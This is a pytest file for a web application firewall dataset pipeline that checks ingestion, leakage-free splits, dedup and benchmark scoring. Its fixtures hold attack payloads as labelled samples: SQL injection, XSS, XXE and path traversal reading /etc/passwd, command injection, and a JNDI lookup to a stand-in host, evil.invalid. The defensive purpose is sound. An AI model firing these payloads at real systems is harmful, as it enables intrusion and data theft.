"""End-to-end tests for pluggable adapters, zero-leakage splits, Air-Gap dedup, and deterministic rebuilds."""

import shutil
import csv
import json
from pathlib import Path

import pyarrow.parquet as pq
import pytest
import yaml

from wafi_datasets.cli import main as cli_main
from wafi_datasets.core.io_zstd import iter_jsonl_zst, sha256_file
from wafi_datasets.core.registry import load_registry
from wafi_datasets.pipeline.audit import run_verify
from wafi_datasets.pipeline.benchmark import score_benchmark_results
from wafi_datasets.pipeline.ingest import run_ingest
from wafi_datasets.pipeline.ml_export import run_ml_export
from wafi_datasets.pipeline.split import run_split


def _build_mini_workspace(tmp_path: Path):
    """Build a self-contained mini raw + repo workspace to test the full pipeline deterministically."""
    raw_root = tmp_path / "raw"
    data_root = tmp_path / "artifacts"
    raw_root.mkdir()

    # Track A external benchmark (HttpParams CSV) containing a known SQLi payload
    atk_dir = raw_root / "attackset"
    atk_dir.mkdir()
    with (atk_dir / "httpparams-full.csv").open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["payload", "length", "attack_type", "label"])
        w.writerow(["1' UNION SELECT null,version()--", "32", "sqli", "anom"])

    # Track B source 1: generic JSONL with attacks (including one overlapping Track A!) + hard/easy benign
    gen_file = raw_root / "mini_http.jsonl"
    rows = []
    # 1 overlapping attack (must be purged from ML train by Cross-Track Dedup Gate!)
    rows.append(
        {
            "id": "overlap_1",
            "label": "attack",
            "attack_class": "sqli",
            "method": "GET",
            "uri": "/search?q=1'%20UNION%20SELECT%20null,version()--",
            "headers": [["Host", "shop.example.com"]],
            "body": "",
            "group_id": "grp_overlap",
        }
    )
    # 15 distinct SQLi / XSS / NoSQL / LDAP / Deser attacks
    samples = [
        ("sqli", "/items?id=1'%20OR%201=1--"),
        ("sqli", "/items?id=2'%20AND%20SLEEP(5)--"),
        ("sqli", "/items?id=3'%20OR%20'a'='a"),
        ("xss", "/comment?body=<script>alert(1)</script>"),
        ("xss", "/comment?body=<svg/onload=alert(2)>"),
        ("nosqli", '/api/login?filter={"$ne":null}'),
        ("nosqli", '/api/users?q={"$where":"return true"}'),
        ("ldap", "/auth?u=*)(|(uid=*))"),
        ("ldap", "/auth?u=admin)(&(password=*))"),
        ("xxe", "/xml"),
        ("ssti", "/render?t={{7*7}}"),
        ("lfi", "/dl?f=../../../../etc/passwd"),
        ("cmdi", "/ping?h=127.0.0.1;cat%20/etc/passwd"),
        ("deserialization", '/rpc?obj=O:8:"stdClass":0:{}'),
        ("jndi", "/log?u=${jndi:ldap://evil.invalid/a}"),
    ]
    for i, (cls, uri) in enumerate(samples):
        body = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>' if cls == "xxe" else ""
        rows.append(
            {
                "id": f"atk_{i}",
                "label": "attack",
                "attack_class": cls,
                "method": "POST" if body else "GET",
                "uri": uri,
                "headers": [
                    ["Host", "app.example.com"],
                    ["X-Trace", f"u_0123456789abcdef"],  # tests anon-hash sanitization!
                ],
                "body": body,
                "group_id": f"grp_atk_{i}",
            }
        )
    # 20 benign requests (mix of hard-benign with SQL/HTML prose and easy benign)
    for i in range(10):
        rows.append(
            {
                "id": f"ben_hard_{i}",
                "label": "benign",
                "attack_class": "benign",
                "method": "GET",
                "uri": f"/docs/post?q=How+to+select+item+{i}+from+O'Brien's+list+<b>tip</b>",
                "headers": [["Host", f"site{i}.example.com"]],
                "body": "",
                "group_id": f"site_hard_{i}",
            }
        )
    for i in range(10):
        rows.append(
            {
                "id": f"ben_easy_{i}",
                "label": "benign",
                "attack_class": "benign",
                "method": "GET",
                "uri": f"/catalog/item/{i}?page={i + 1}&sort=price",
                "headers": [["Host", f"site{i}.example.com"]],
                "body": "",
                "group_id": f"site_easy_{i}",
            }
        )
    gen_file.write_text("\n".join(json.dumps(r) for r in rows) + "\n", "utf-8")

    # Track B source 2: minimal Nuclei YAML with both 2024 (train/holdout) and 2026 (eval_temporal) + API CVE
    cve_root = raw_root / "cves"
    (cve_root / "2024").mkdir(parents=True)
    (cve_root / "2026").mkdir(parents=True)
    (cve_root / "2024" / "CVE-2024-0001.yaml").write_text(
        yaml.safe_dump(
            {
                "id": "CVE-2024-0001",
                "info": {"name": "Test 2024 SQLi", "tags": "cve,sqli"},
                "http": [
                    {
                        "method": "GET",
                        "path": ["{{BaseURL}}/v1/orders?id=1'%20UNION%20SELECT%201,2--"],
                    }
                ],
            }
        ),
        "utf-8",
    )
    (cve_root / "2026" / "CVE-2026-9999.yaml").write_text(
        yaml.safe_dump(
            {
                "id": "CVE-2026-9999",
                "info": {"name": "Test 2026 SSTI", "tags": "cve,ssti"},
                "http": [
                    {
                        "method": "GET",
                        "path": ["{{BaseURL}}/v2/tpl?expr={{7*7}}"],
                    }
                ],
            }
        ),
        "utf-8",
    )
    (cve_root / "2026" / "CVE-2026-8888.yaml").write_text(
        yaml.safe_dump(
            {
                "id": "CVE-2026-8888",
                "info": {"name": "Test 2026 IDOR API", "tags": "cve,idor"},
                "http": [
                    {
                        "method": "GET",
                        "path": ["{{BaseURL}}/api/v1/users/42/profile"],
                    }
                ],
            }
        ),
        "utf-8",
    )

    # Copy real schemas/taxonomy/ml_profiles/holdout_guard into mini repo
    real_cfg = load_registry()
    mini_repo = tmp_path / "repo"
    (mini_repo / "registry").mkdir(parents=True)
    (mini_repo / "schemas").mkdir(parents=True)
    (mini_repo / "manifests").mkdir(parents=True)
    for p in (real_cfg.repo_root / "schemas").glob("*.json"):
        (mini_repo / "schemas" / p.name).write_text(p.read_text("utf-8"), "utf-8")
    (mini_repo / "registry" / "taxonomy.yaml").write_text(
        (real_cfg.repo_root / "registry" / "taxonomy.yaml").read_text("utf-8"), "utf-8"
    )
    shutil.copytree(real_cfg.repo_root / "registry" / "exams", mini_repo / "registry" / "exams")
    (mini_repo / "registry" / "ml_profiles.yaml").write_text(
        # A dozen records cannot satisfy limits meant for the full dataset.
        (real_cfg.repo_root / "registry" / "ml_profiles.yaml").read_text("utf-8").replace("quality_checks: true", "quality_checks: false"),
        "utf-8",
    )
    (mini_repo / "manifests" / "holdout_guard.json").write_text(
        (real_cfg.repo_root / "manifests" / "holdout_guard.json").read_text("utf-8"), "utf-8"
    )
    (mini_repo / "registry" / "sources.yaml").write_text(
        yaml.safe_dump(
            {
                "defaults": {
                    "raw_root": str(raw_root),
                    "data_root": str(data_root),
                    "split_salt": json.loads(
                        (real_cfg.repo_root / "manifests" / "holdout_guard.json").read_text("utf-8")
                    )["split_salt"],
                    "holdout_ratio": 0.20,
                    "val_ratio_of_dev": 0.125,
                },
                "sources": {
                    "ext_httpparams": {
                        "enabled": True,
                        "track": "external_benchmark",
                        "adapter": "external_verbatim",
                        "path": "attackset/httpparams-full.csv",
                        "license": "MIT",
                        "fingerprint_format": "httpparams_csv",
                    },
                    "mini_http": {
                        "enabled": True,
                        "track": "lakehouse",
                        "adapter": "generic_jsonl",
                        "path": "mini_http.jsonl",
                        "license": "MIT",
                        "options": {"group_column": "group_id"},
                        "split": {"strategy": "stratified_group"},
                    },
                    "mini_cves": {
                        "enabled": True,
                        "track": "lakehouse",
                        "adapter": "nuclei_cve",
                        "path": "cves",
                        "license": "MIT",
                        "options": {"since_year": 2024, "until_year": 2026, "include_api_security": True},
                        "split": {"strategy": "temporal_and_stratified_cve", "temporal_start_year": 2025},
                    },
                },
            }
        ),
        "utf-8",
    )
    return mini_repo, raw_root, data_root


def test_air_gap_refuses_external_benchmark_ingest(tmp_path: Path):
    mini_repo, _, _ = _build_mini_workspace(tmp_path)
    cfg = load_registry(repo_root=mini_repo)
    with pytest.raises(ValueError, match="AIR-GAP VIOLATION"):
        run_ingest(cfg, sources=["ext_httpparams"])


def test_full_pipeline_reproducible_and_leakage_free(tmp_path: Path):
    mini_repo, _, data_root = _build_mini_workspace(tmp_path)
    cfg = load_registry(repo_root=mini_repo)

    # First full build
    run_ingest(cfg, force=True)
    sp1 = run_split(cfg)
    ml1 = run_ml_export(cfg, profile_name="semantic_cascade_v1")
    ver1 = run_verify(cfg, write_lock=True, snapshot_tag="test_v1")

    assert ver1["passed"] is True, ver1["errors"]
    assert sp1["leakage_check"]["passed"] is True
    assert ml1["shortcut_audit_passed"] is True

    # Confirm 2026 CVE landed in eval_temporal and API CVE landed in api_security
    temporal_recs = list(iter_jsonl_zst(data_root / "02_splits" / "eval_temporal" / "attacks_in_scope.jsonl.zst"))
    assert any(r["cve_id"] == "CVE-2026-9999" for r in temporal_recs)
    api_recs = list(iter_jsonl_zst(data_root / "02_splits" / "api_security" / "cves_api_security_temporal.jsonl.zst"))
    assert any(r["cve_id"] == "CVE-2026-8888" and r["attack_class"] == "idor_bola" for r in api_recs)
    # The routine API security file holds no holdout record; the holdout part is its own file.
    assert all(r["eval_split"] == "eval_temporal" for r in api_recs)
    api_holdout = data_root / "02_splits" / "api_security" / "cves_api_security_holdout.jsonl.zst"
    if api_holdout.exists():
        assert all(r["eval_split"] == "locked_holdout" for r in iter_jsonl_zst(api_holdout))
    assert not (data_root / "02_splits" / "api_security" / "cves_api_security.jsonl.zst").exists()

    # Confirm Track A overlapping payload was purged from ML train + anon hash sanitized
    train_tbl = pq.read_table(data_root / "03_ml" / "semantic_cascade_v1" / "train-00000.parquet")
    train_rows = train_tbl.to_pylist()
    assert all("UNION SELECT null,version()--" not in r["value"] for r in train_rows)
    assert all("u_0123456789abcdef" not in r["value"] for r in train_rows)

    # Save exact holdout SHA-256, rebuild cleanly from raw data, verify deterministic parity!
    holdout_sha_1 = sha256_file(data_root / "02_splits" / "locked_holdout" / "attacks_in_scope.jsonl.zst")
    run_ingest(cfg, force=True)
    run_split(cfg)
    holdout_sha_2 = sha256_file(data_root / "02_splits" / "locked_holdout" / "attacks_in_scope.jsonl.zst")
    assert holdout_sha_1 == holdout_sha_2


def test_split_files_a_benign_redirect_probe_as_an_attack(tmp_path: Path):
    mini_repo, raw_root, data_root = _build_mini_workspace(tmp_path)
    probe = {
        "id": "zap_redirect",
        "label": "benign",
        "attack_class": "benign",
        "method": "GET",
        "uri": "/blog/5;URL='http://8501779237819759495.owasp.org'/index.php",
        "headers": [["Host", "shop.example.com"]],
        "body": "",
        "group_id": "grp_zap_redirect",
    }
    with (raw_root / "mini_http.jsonl").open("a", encoding="utf-8") as f:
        f.write(json.dumps(probe) + "\n")
    cfg = load_registry(repo_root=mini_repo)
    run_ingest(cfg, force=True)
    summary = run_split(cfg)

    found = [
        (path.parent.name, path.name.split(".")[0], rec)
        for path in (data_root / "02_splits").glob("*/*.jsonl.zst")
        for rec in iter_jsonl_zst(path)
        if "owasp.org" in str(rec.get("uri"))
    ]
    assert [name for _split, name, _rec in found] == ["attacks_out_of_scope"]
    rec = found[0][2]
    assert (rec["label"], rec["attack_class"], rec["eval_scope"]) == ("attack", "open_redirect", "out_of_scope")
    assert summary["sources"]["mini_http"]["counts"]["relabelled_redirect_probes"] == 1


def test_benchmark_dual_scorer_separates_protocol_reject_from_waf():
    rows = [
        {"label": "attack", "status": 403},
        {"label": "attack", "status": 400},
        {"label": "attack", "status": 200},
        {"label": "benign", "status": 400},  # malformed benign rejected at HTTP layer
        {"label": "benign", "status": 403},  # true WAF FP
        {"label": "benign", "status": 200},
    ]
    res = score_benchmark_results(rows, suite="blazehttp", engine="wafi")
    assert res["attacks"]["verbatim_blocked"] == 2
    assert res["attacks"]["waf_403_blocked"] == 1
    assert res["attacks"]["protocol_rejected"] == 1
    assert res["benign"]["verbatim_blocked"] == 2
    assert res["benign"]["waf_403_blocked"] == 1
    assert res["benign"]["protocol_rejected"] == 1


def test_regression_surrogate_utf8_early_break_and_blazehttp_white_black(tmp_path: Path):
    """Regression tests for real-data edge cases caught during full 2M-record build."""
    from wafi_datasets.core.io_zstd import ZstdJsonlWriter
    from wafi_datasets.pipeline.benchmark import ExternalFingerprints, _scan_blazehttp
    from wafi_datasets.pipeline.ml_export import _clean_utf8, _write_parquet_shards, format_model_input

    # 1. Unpaired UTF-16 surrogates from JSON escapes (\udaaf) must sanitize cleanly for PyArrow
    bad = "foo\udaafbar"
    clean = _clean_utf8(bad)
    assert "\udaaf" not in clean
    row = {
        "record_id": "test:1",
        "source": "test",
        "split": "train",
        "split_group": "g1",
        "label": 1,
        "is_hard_benign": False,
        "label_trust": "strict",
        "construct_grade": "strong_construct",
        "sample_weight": 1.0,
        "langs": ["xss"],
        "lang_mask": 8,
        "surface": "query",
        "method": "GET",
        "param_key": "q",
        "value": clean,
        "model_input": format_model_input("query", "GET", "q", bad),
        "is_augmented": False,
        "difficulty_tier": "unknown",
        "value_sha256": "a" * 64,
        "source_raw_sha256": "b" * 64,
        "payload_skeleton": "0123456789abcdef",
    }
    shards = _write_parquet_shards([row], tmp_path, "train", 100)
    assert shards[0]["rows"] == 1

    # 2. Early break out of iter_jsonl_zst must NOT raise SIGPIPE RuntimeError
    zpath = tmp_path / "many.jsonl.zst"
    with ZstdJsonlWriter(zpath) as w:
        for i in range(5000):
            w.write({"i": i, "pad": "x" * 200})
    first = next(iter_jsonl_zst(zpath))
    assert first["i"] == 0

    # 3. BlazeHTTP .white and .black testcases must be fingerprinted (raw_hashes for all, value_skeletons for .black attacks only)
    bh_dir = tmp_path / "bh" / "testcases" / "00"
    bh_dir.mkdir(parents=True)
    (bh_dir / "a.white").write_bytes(b"GET /ok?x=hello HTTP/1.1\r\nHost: a.test\r\n\r\n")
    (bh_dir / "b.black").write_bytes(b"GET /bad?q=1'+OR+1=1-- HTTP/1.1\r\nHost: a.test\r\n\r\n")
    fps = ExternalFingerprints(set(), set(), set(), {})
    assert _scan_blazehttp(tmp_path / "bh", fps) == 2
    assert len(fps.raw_hashes) >= 2
    assert len(fps.value_skeletons) == 1
